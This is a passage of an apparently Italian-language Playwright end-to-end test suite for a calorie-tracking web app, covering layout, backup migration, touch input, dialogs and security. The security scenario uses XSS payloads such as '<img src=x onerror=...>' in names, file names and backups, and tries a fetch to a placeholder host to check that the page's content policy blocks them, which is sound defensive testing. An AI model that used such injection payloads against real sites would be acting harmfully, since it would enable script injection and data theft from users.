      await a.$('[data-meal-id=breakfast]').click(); await a.page.waitForTimeout(100); await look('pasto'); for (let i = 0; i < 3; i++) await a.page.keyboard.press('Escape');
      for (const kind of ['recipe', 'edit-favorite', 'custom']) { await a.go('#recipes'); await a.$(`[data-library-edit="${kind}"]`).first().click(); await a.page.waitForTimeout(150); await look(`modifica ${kind}`); for (let i = 0; i < 3; i++) await a.page.keyboard.press('Escape'); }
      ok(`${width} px, testo ${textSize}, tema ${theme === 'dark' ? 'scuro' : 'chiaro'}: tutto al suo posto`, found.length === 0, [...new Set(found)].join(' | '));
      // Le cifre accanto all'anello: «kcal» sta a fianco di tutte e tre o sotto tutte e tre (con il testo più grande, se non c'è spazio), mai una sì e una no.
      await a.go('#home');
      const beside = await a.page.evaluate(() => [...document.querySelectorAll('#kcal-goal, #kcal-eaten, #kcal-burned')].filter(number => number.offsetParent)
        .map(number => { const [one, other] = [number, number.nextElementSibling].map(el => el.getBoundingClientRect()); return other.top < one.bottom && other.left > one.left; }));
      ok(`${width} px, testo ${textSize}, tema ${theme === 'dark' ? 'scuro' : 'chiaro'}: accanto all'anello «kcal» sta ${textSize === 'normal' ? 'a fianco di ogni cifra' : 'nello stesso posto per ogni cifra'}`,
        beside.length === 3 && beside.every(value => value === (textSize === 'normal' || beside[0])), JSON.stringify(beside));
    }));
  },
  async aggiornamento({ start, ok }) {
    for (const version of ['1.0.0', '1.1.0', '1.2.0']) {
      const old = JSON.parse(require('fs').readFileSync(require('path').join(__dirname, '..', 'test', 'fixtures', `app-${version}.json`), 'utf8'));
      const a = await start({ storage: old.storage, at: '2026-12-16T21:00:00' });
      const eaten = Object.values(old.backup.logs['2026-12-16']).flat().reduce((sum, item) => sum + item.kcal, 0);
      ok(`${version}: la Home riparte da dove era, con la serie e il tema scelto`, (await a.text('#kcal-eaten')).replace('.', '') === String(eaten) && (await a.text('#streak-badge-count')) === '5'
        && await a.page.evaluate(() => document.documentElement.dataset.theme === 'dark'), `${await a.text('#kcal-eaten')} kcal, serie ${await a.text('#streak-badge-count')}`);
      for (const hash of ['#diary', '#recipes', '#progress', '#settings', '#settings/data', '#home']) { await a.go(hash); ok(`${version}: ${hash} senza overflow`, await a.noOverflow()); }
      await a.page.waitForFunction(() => localStorage.getItem('fitkia:v1:labels') === null);
      const labels = await a.page.evaluate(() => new Promise(done => { const r = indexedDB.open('fitkia'); r.onsuccess = () => { const q = r.result.transaction('labels').objectStore('labels').getAll(); q.onsuccess = () => done(q.result); }; }));
      ok(`${version}: la foto dell'etichetta si sposta in IndexedDB, identica`, JSON.stringify(labels) === JSON.stringify(Object.values(old.backup.labelPhotos)), `${labels.length} foto`);
      // Telefono nuovo: lo stesso backup dalla prima schermata.
      const b = await start({ profile: null, at: '2026-12-16T21:00:00' });
      await b.$('#onboarding-restore-file').setInputFiles({ name: `fitkia-${version}.json`, mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(old.backup)) });
      await b.page.waitForSelector('#import-dialog[open]'); await b.$('#import-confirm').click(); await b.page.waitForSelector('#app-section', { state: 'visible' });
      ok(`${version}: il backup si ripristina su un telefono nuovo`, require('util').isDeepStrictEqual(await b.stored('logs'), old.backup.logs) && (await b.text('#kcal-eaten')).replace('.', '') === String(eaten));
    }
  },
  async sicurezza({ start, ok }) {
    // Nomi scritti apposta per diventare HTML, come potrebbero arrivare da un backup costruito da altri: ovunque devono restare testo.
    const EVIL = '<img src=x onerror="window.__bucato=1">', SHORT = '<img src=x onerror=__bucato=1>';   // la seconda sta nei 30 caratteri dei nomi corti
    const food = { id: 'mio-1', name: EVIL.slice(0, 40), custom: true, per100g: { kcal: 100, protein: 1, carbs: 1, fat: 1 }, portions: [{ label: '<s>1</s>', grams: 30 }] };
    const per100g = { kcal: 100, protein: 1, carbs: 1, fat: 1 };
    const recipe = { id: 'mio-2', name: `Zuppa ${SHORT}`, custom: true, per100g, portions: [{ label: '1 porzione', grams: 100 }], recipe: { cookedWeightG: 100, servings: 1, ingredients: [{ foodId: 'x', name: EVIL, grams: 100, kcal: 100, protein: 1, carbs: 1, fat: 1 }] } };
    const evil = { profile: { ...PROFILE, name: EVIL }, customFoods: [food, recipe],
      logs: { [dayKey(0)]: day({ lunch: [entry(300, { name: EVIL, brand: EVIL, foodId: 'mio-1' })], dinner: [entry(200, { name: EVIL, foodId: null, quick: true, grams: 100, missing: [] })] }), [dayKey(1)]: day({ lunch: [entry(1500, { name: EVIL })] }) },
      favorites: [{ id: 'f1', name: SHORT, items: [{ foodId: null, name: EVIL, grams: 100, kcal: 100, protein: 1, carbs: 1, fat: 1 }] }], journal: { [dayKey(0)]: { note: EVIL, mood: 3 } },
      habits: { water: {}, weight: [], supplements: [{ id: 's1', name: SHORT }], checks: {} }, exercises: { [dayKey(0)]: [{ id: 'x1', name: EVIL, kcal: 100, note: EVIL }] }, plans: { [dayKey(-1)]: day({ lunch: [entry(300, { name: EVIL })] }) } };
    const a = await start({ seed: evil, at: '2026-12-10T20:00:00' });
    const clean = () => a.page.evaluate(() => window.__bucato === undefined && document.querySelectorAll('img[src="x"], s').length === 0);
    for (const hash of ['#home', '#diary', '#recipes', '#progress', '#settings', ...['goal', 'macros', 'nutrients', 'personal', 'appearance', 'reminders', 'export', 'data', 'privacy'].map(name => `#settings/${name}`)]) await a.go(hash);
    await a.go('#home');
    // Ogni finestra con dentro qualcosa scritto dall'utente: un tocco vero su ciò che la apre, poi Esc.
    const opened = [];
    for (const opener of ['#streak-badge', '[data-open-dialog="water-dialog"]', '[data-open-dialog="supplements-dialog"]', '#journal-open', '#exercise-card [data-edit-exercise], #exercise-list button', '#exercise-mode [data-open-dialog]']) {
      const target = a.$(opener).first();
      if (await target.count() === 0 || !(await target.isVisible())) continue;
      await target.click(); await a.page.waitForTimeout(80);
      opened.push(await a.page.evaluate(() => document.querySelector('dialog[open]')?.id ?? null));
      await a.page.keyboard.press('Escape'); await a.page.waitForTimeout(80);
    }
    ok('le finestre con testi dell\'utente si sono aperte davvero', ['streak-dialog', 'water-dialog', 'supplements-dialog', 'journal-dialog', 'exercise-dialog', 'exercise-goal-dialog'].every(id => opened.includes(id)), opened.join(' '));
    await a.$('#plan-tomorrow').click(); await a.page.waitForTimeout(80);
    ok('domani si apre con il piano', (await a.text('#meal-list')).includes(EVIL)); await a.$('#day-banner-back').click();
    await a.go('#recipes'); await a.$('#recipes-list button, #recipes-page button').filter({ hasText: 'Zuppa' }).first().click(); await a.page.waitForTimeout(200);
    await a.page.keyboard.press('Escape'); await a.page.keyboard.press('Escape'); await a.go('#home');
    await a.$('#add-food-button').click(); await a.page.waitForTimeout(200);
    for (const query of ['', '<img', 'zuppa']) { await a.page.fill('#food-search', query); await a.page.waitForTimeout(350); }
    ok('i nomi scritti dall\'utente restano testo in ogni pagina, finestra e ricerca', await clean(), await a.page.evaluate(() => document.querySelector('img[src="x"], s')?.parentElement?.outerHTML.slice(0, 200) ?? ''));
    await a.page.keyboard.press('Escape'); await a.page.keyboard.press('Escape'); await a.page.keyboard.press('Escape');
    // Lo stesso contenuto da un backup costruito da altri: anteprima, ripristino, esportazioni.
    await a.go('#settings/data');
    const [saved] = await Promise.all([a.page.waitForEvent('download'), a.$('#export-button').click()]);
    await a.$('#import-file').setInputFiles({ name: '<img src=x onerror=window.__bucato=1>.json', mimeType: 'application/json', buffer: require('fs').readFileSync(await saved.path()) });
    await a.page.waitForSelector('#import-dialog[open]').catch(async () => ok(`anteprima: ${await a.text('#import-error')}`, false)); await a.page.waitForTimeout(100);
    ok('l\'anteprima del ripristino mostra solo testo', await clean());
    await a.page.locator('#import-mode label', { hasText: 'Sostituisci' }).click(); await a.$('#import-confirm').click(); await a.until(() => !document.querySelector('#import-dialog').open);
    for (const hash of ['#home', '#diary', '#recipes', '#progress', '#home']) await a.go(hash);
    ok('e dopo averlo ripristinato anche le pagine', await clean() && (await a.text('#meal-list')).includes(EVIL));
    ok('nessun errore della politica nell\'uso normale', a.errors.length === 0, a.errors.join(' | '));
    a.errors.length = 0;
    // E se un giorno uno scappasse: la politica della pagina ferma il codice in linea e gli invii verso altri siti.
    const blocked = await a.page.evaluate(async () => {
      const hits = [];
      document.addEventListener('securitypolicyviolation', event => hits.push(event.effectiveDirective));
      const box = document.createElement('div');
      box.innerHTML = '<img src="data:image/gif;base64,R0lGODlhAQABAAAAACwAAAAAAQABAAA=" onload="window.__bucato=1">';
      document.body.append(box);
      const sent = await fetch('https://esempio.invalid/?dati=1').then(() => true, () => false);
      await new Promise(resolve => setTimeout(resolve, 200));
      box.remove();
      return { ran: window.__bucato === 1, sent, hits };
    });
    ok('codice in linea e connessioni esterne bloccati', !blocked.ran && !blocked.sent && blocked.hits.includes('script-src-attr') && blocked.hits.includes('connect-src'), JSON.stringify(blocked));
    a.errors.length = 0;                                   // le due violazioni volute finiscono nella console
  },
  // Il tema e la dimensione del testo scelti a mano valgono ovunque: anche nell'informativa, che è una pagina a sé dentro una finestra (di notte non deve abbagliare).
  async aspetto({ start, ok }) {
    for (const [system, theme, canvas] of [['light', 'dark', 'rgb(19, 21, 26)'], ['dark', 'light', 'rgb(243, 242, 239)']]) {
      const a = await start({ seed: { meta: { appearance: { theme, textSize: 'large' } } }, hash: '#settings/privacy', context: { colorScheme: system } });
      await a.$('#privacy-button').click();
      await a.page.waitForFunction(() => getComputedStyle(document.getElementById('privacy-frame')).opacity === '1');
      const look = await a.$('#privacy-frame').evaluate(({ contentWindow: page, contentDocument: { body, documentElement } }) => ({ canvas: page.getComputedStyle(body).backgroundColor, text: page.getComputedStyle(documentElement).fontSize }));
      ok(`telefono ${system === 'light' ? 'chiaro' : 'scuro'}, tema scelto ${theme === 'dark' ? 'scuro' : 'chiaro'}: l'informativa lo segue, con il testo grande`, look.canvas === canvas && Math.abs(parseFloat(look.text) - 18.4) < .05, JSON.stringify(look));
    }
  },

  // Ogni pagina, da un telefono stretto al computer: niente esce di lato e i comandi affiancati (7 giorni, 30 giorni…) stanno su una riga.
  async larghezze({ start, ok }) {
    const PAGES = ['#home', '#diary', '#recipes', '#progress', '#settings', ...['goal', 'macros', 'nutrients', 'personal', 'appearance', 'reminders', 'export', 'data', 'privacy'].map(name => `#settings/${name}`)];
    const seed = { logs: { [dayKey(0)]: day({ lunch: [entry(900, { name: 'Insalatona di farro con verdure grigliate e feta' })], dinner: [entry(700)] }), [dayKey(1)]: day({ lunch: [entry(1900)] }) }, exercises: { [dayKey(0)]: [{ id: 'x', name: 'Allenamento gambe in palestra', kcal: 1240 }] },
      habits: { water: {}, weight: [{ date: dayKey(1), kg: 103.7 }], supplements: [{ id: 's', name: 'Vitamina D' }], checks: {} } };
    for (const [width, textSize] of [[360], [390], [430], [1280], [360, 'xlarge']]) {
      const a = await start({ seed: { ...seed, ...(textSize ? { meta: { appearance: { textSize } } } : {}) }, at: '2026-12-10T19:30:00', context: { viewport: { width, height: 800 } } });
      const wide = [], broken = [], issues = new Set();
      for (const hash of PAGES) {
        await a.go(hash);
        if (!(await a.noOverflow())) wide.push(hash);
        (await a.page.evaluate(layoutIssues)).forEach(issue => issues.add(`${hash} ${issue}`));
        if (hash === '#home' && !(await a.page.evaluate(() => [...document.querySelectorAll('#today-brief > *')].every(el => el.scrollWidth <= el.clientWidth)))) wide.push('un riquadro di «Oggi in breve»');
        if (!textSize) broken.push(...await a.page.evaluate(() => [...document.querySelectorAll('.segmented .choice')].filter(el => el.offsetParent && el.getBoundingClientRect().height > 47).map(el => el.textContent.trim())));
      }
      ok(`${width} px${textSize ? ' con il testo molto grande' : ''}: niente esce di lato`, wide.length === 0, wide.join(', '));
      if (!textSize) ok(`${width} px: i comandi affiancati stanno su una riga`, broken.length === 0, broken.join(', '));
      ok(`${width} px${textSize ? ' con il testo molto grande' : ''}: numeri e segni restano con la loro parola`, issues.size === 0, [...issues].join(' | '));
    }
  },

  // Un tocco vale subito: appena scritto in un campo (uscendone niente deve spostarsi o ridisegnarsi sotto il dito, o il browser non fa partire il clic e non si salva niente) e appena cambiata pagina.
  async subito({ start, ok }) {
    const food = (id, extra = {}) => ({ id, name: `Zuppa ${id}`, custom: true, per100g: { kcal: 60, protein: 3, carbs: 8, fat: 2 }, ...extra });
    const items = ['Riso', 'Uova'].map(name => ({ foodId: null, name, grams: 100, kcal: 130, protein: 8, carbs: 20, fat: 2 }));
    const a = await start({ profile: { ...PROFILE, goal: 'lose', targetWeightKg: 60 }, context: { hasTouch: true }, seed: {
      logs: { [dayKey(0)]: day({ breakfast: [entry(200)] }) }, favorites: [{ id: 'f1', name: 'Cena tipo', items }], customFoods: [food('mio-1', { recipe: { cookedWeightG: 200, servings: 2, ingredients: items } })] } });
    const lost = [];
    const tapReaches = async button => {                       // si tocca dov'è adesso: il clic arriva proprio lì?
      const box = await a.$(button).first().evaluate((el, button) => {
        window.reached = false; document.addEventListener('click', event => { window.reached = Boolean(event.target.closest(button)); }, { capture: true, once: true });
        el.scrollIntoView({ block: 'center' }); const { left, top, width, height } = el.getBoundingClientRect(); return { x: left + width / 2, y: top + height / 2 };
      }, button);
      await a.page.touchscreen.tap(box.x, box.y); await a.page.waitForTimeout(50);
      return a.page.evaluate(() => window.reached);
    };
    const typeAndTap = async (field, text, button) => {
      await a.$(field).first().fill(''); await a.$(field).first().pressSequentially(text);
      if (!(await tapReaches(button))) lost.push(button);
    };
    const closeAll = async () => { while (await a.page.evaluate(() => document.querySelector('dialog[open]') !== null)) { await a.page.goBack(); await a.settled(); } };
    await a.go('#settings/goal');
    await typeAndTap('#goal-form [name=targetWeightKg]', '58', '#goal-form [type=submit]');
    ok('il peso obiettivo si salva al primo tocco', (await a.stored('profile')).targetWeightKg === 58, JSON.stringify((await a.stored('profile')).targetWeightKg));
    await typeAndTap('#settings-manual-kcal input', '1900', '#settings-manual-kcal button');
    await a.go('#settings/macros'); await typeAndTap('#macro-form [name=protein]', '33', '#macro-balance'); await typeAndTap('#macro-form [name=protein]', '31', '#macro-form [type=submit]');
    await a.go('#settings/nutrients'); await typeAndTap('#nutrient-goals-form input[type=text]:not([disabled])', '22', '#nutrient-goals-form [type=submit]');
    await a.go('#settings/personal'); await typeAndTap('#personal-form [name=age]', '31', '#personal-form [type=submit]');
    await a.go('#progress'); await typeAndTap('#weight-form [name=weightKg]', '64,2', '#weight-form [type=submit]');
    await a.$('#body-metric button').nth(1).tap(); await typeAndTap('#measures-fields input', '70', '#measures-form [type=submit]');
    await a.go('#recipes'); await a.$('[data-library-edit="edit-favorite"]').tap(); await typeAndTap('#favorite-edit-items input', '120', '#favorite-edit-items li:nth-child(2) button'); await closeAll();
    await a.go('#home'); await a.$('#exercise-add').tap(); await a.page.fill('#exercise-form [name=name]', 'Corsa'); await typeAndTap('#exercise-form [name=kcal]', '250', '#exercise-form [type=submit]');
    await a.settled(); await a.$('[data-open-dialog="supplements-dialog"]').tap(); await typeAndTap('#supplement-form input', 'Magnesio', '#supplement-form [type=submit]'); await closeAll();
    await a.$('[data-meal-id=lunch]').tap(); await a.$('#quick-add-open').tap(); await typeAndTap('#quick-form [name=kcal]', '500', '#quick-save'); await closeAll();
    await a.$('#journal-open').tap(); await typeAndTap('#journal-note', 'Cena con amici', '[data-mood="4"]');
    const { note, mood } = Object.values(await a.stored('journal'))[0];
    ok('l\'umore si salva anche toccandolo appena scritta la nota', note === 'Cena con amici' && mood === 4, JSON.stringify({ note, mood }));
    await typeAndTap('#journal-note', 'Cena con amici e dolce', '#journal-done');
    ok('in ogni modulo il tocco arriva al suo pulsante', lost.length === 0, lost.join(', '));
    await closeAll(); const late = [];
    for (const [page, button] of [['progress', '[data-nav=diary]'], ['diary', '[data-nav=recipes]'], ['recipes', '#recipes-new-food'], ['home', '#add-food-button']]) {
      await closeAll(); await a.page.evaluate(page => { location.hash = `#${page}`; }, page); await a.page.waitForSelector(`[data-view=${page}]`, { state: 'visible' });
      if (!(await tapReaches(button))) late.push(`${page}: ${button}`);
    }
    ok('appena cambiata pagina il tocco vale subito, anche sulla barra in basso', late.length === 0, late.join(', '));
  },

  // Quello che si scrive e non si è ancora salvato resta com'è quando l'app si ridisegna: un interruttore lì accanto, una versione nuova pronta, un'altra finestra aperta.
  async bozze({ start, ok }) {
    const a = await start({ hash: '#settings/goal', profile: { ...PROFILE, goal: 'lose', targetWeightKg: 60 } });
    const redraw = () => a.page.evaluate(async () => { const { setState } = await import('/src/store.js'); setState({ updateReady: true }); });
    await a.$('#goal-form [name=targetWeightKg]').fill('58'); await a.$('#settings-rate label:has([value="0.25"])').click();
    const preview = await a.text('#goal-preview');
    await a.$('#exercise-to-goal').click();
    const kept = () => a.page.evaluate(() => { const { targetWeightKg, weeklyRateKg } = document.querySelector('#goal-form').elements; return `${targetWeightKg.value} ${weeklyRateKg.value}`; });
    ok('accendendo un interruttore lì accanto il nuovo obiettivo, non ancora salvato, resta scritto', (await kept()) === '58 0.25' && preview !== '' && (await a.text('#goal-preview')) === preview, await kept());
    await a.$('#goal-form [type=submit]').click();
    ok('e poi si salva quello', (await a.stored('profile')).targetWeightKg === 58 && (await a.stored('profile')).weeklyRateKg === 0.25 && (await a.text('#goal-preview')) === '');
    await a.$('#settings-manual-kcal input').fill('1900'); await a.$('#goal-form [name=targetWeightKg]').focus(); await redraw();
    const lost = [(await a.$('#settings-manual-kcal input').inputValue()) === '1900' ? '' : 'obiettivo a mano'];
    for (const [section, field, text] of [['personal', '#personal-form [name=age]', '45'], ['nutrients', '#nutrient-goals-form input[type=text]', '22'], ['macros', '#macro-protein', '33']]) {
      await a.go(`#settings/${section}`); await a.$(field).first().fill(text); await redraw();
      if ((await a.$(field).first().inputValue()) !== text) lost.push(section);
    }
    ok('una versione nuova che arriva mentre si scrive non cancella niente', lost.filter(Boolean).length === 0, lost.filter(Boolean).join(', '));
    await a.go('#settings/goal');
    await a.$('#goal-form [name=targetWeightKg]').fill('55'); await a.go('#settings/personal'); await a.go('#settings/goal');
    ok('uscendo dalla pagina senza salvare si ritrovano i valori salvati', (await kept()) === '58 0.25' && (await a.text('#goal-preview')) === '', await kept());
  },

  // Esc, un tocco fuori e «indietro» chiudono OGNI finestra, e la pagina sotto resta quella.
  async chiusure({ start, ok }) {
    const a = await start({ hash: '#diary' });
    const ids = await a.page.evaluate(() => [...document.querySelectorAll('dialog')].map(d => d.id).filter(id => id !== 'scan-dialog'));
    const open = id => a.page.evaluate(async id => { const { openSheet } = await import('/src/ui/sheetStack.js'); openSheet(document.getElementById(id)); }, id);
    const WAYS = { Esc: () => a.page.keyboard.press('Escape'), 'tocco fuori': () => a.page.mouse.click(180, 3), indietro: () => a.page.goBack() };
    const stuck = [], small = [];
    for (const id of ids) {
      for (const [way, leave] of Object.entries(WAYS)) {
        await open(id); await a.page.waitForTimeout(20);
        if (way === 'Esc') { const box = await a.$(`#${id}`).boundingBox(); if (box.x < 0 || box.width > 360 || box.height > 780) small.push(id); }
        await leave(); await a.until(id => !document.getElementById(id).open && history.state?.sheet !== true, id);
        if (await a.isOpen(`#${id}`) || (await a.page.evaluate(() => location.hash)) !== '#diary') { stuck.push(`${id} con ${way}`); await a.page.evaluate(id => document.getElementById(id).close(), id); await a.page.waitForTimeout(40); }
      }
    }
    ok(`${ids.length} finestre: Esc, tocco fuori e indietro le chiudono tutte`, ids.length >= 15 && stuck.length === 0, stuck.join(', '));
    ok('nessuna finestra esce dallo schermo a 360 px', small.length === 0, small.join(', '));
  },

  async finestre({ start, ok }) {
    // La scheda del browser e l'app installata usano gli stessi dati: ognuna deve vedere ciò che scrive l'altra.
    const a = await start({ seed: { logs: { [dayKey(0)]: day({ breakfast: [entry(200)] }) } } });
    const other = await a.ctx.newPage();
    await other.clock.install({ time: new Date(NOW) });
    await other.goto(BASE); await other.waitForSelector('#app-section', { state: 'visible' });
    const water = '#water-dialog [data-water="250"]';
    const drink = page => page.evaluate(s => document.querySelector(s).click(), water);
    const drunk = '[data-open-dialog="water-dialog"]', was = await other.locator(drunk).textContent();
    await drink(a.page); await other.waitForFunction(([s, was]) => document.querySelector(s).textContent !== was, [drunk, was], { timeout: 5000 }).catch(() => {});
    await drink(other); await other.waitForTimeout(150);
    const total = Object.values((await a.stored('habits')).water)[0];
    ok('un bicchiere per finestra: sono due', total === 500, String(total));
    await a.go('#settings/data');
    await a.$('#delete-button').click(); await a.$('#delete-confirm').click(); await other.waitForSelector('#onboarding-section', { state: 'visible', timeout: 5000 }).catch(() => {});
    ok('cancellare tutto in una finestra vale anche nell\'altra, che non riscrive niente', await other.locator('#onboarding-section').isVisible() && (await a.stored('profile')) === null && (await a.stored('logs')) === null);
  },
};

(async () => {
  const only = process.argv[2];
  const browser = await launch();
  const names = Object.keys(scenarios).filter(name => !only || name === only);
  const run = async name => {
    const opened = [];
    const start = async options => { const app = await open(browser, options); app.page.setDefaultTimeout(8000); opened.push(app); return app; };
    const ok = check(name);
    try { await scenarios[name]({ browser, start, ok }); } catch (e) { ok(`scenario interrotto: ${e.message.split('\n').slice(0, 3).join(' ')}`, false); }
    ok('nessun errore JavaScript e nessuna richiesta ad altri siti', opened.every(app => app.errors.length === 0 && app.outside.length === 0), opened.flatMap(app => [...app.errors, ...app.outside]).join(' | '));
    await Promise.all(opened.map(app => app.ctx.close()));
  };
  while (names.length) await Promise.all(names.splice(0, 4).map(run));
  console.log(`\n${results.filter(Boolean).length}/${results.length} controlli superati`);
  await browser.close();
  process.exit(results.every(Boolean) ? 0 : 1);
})();
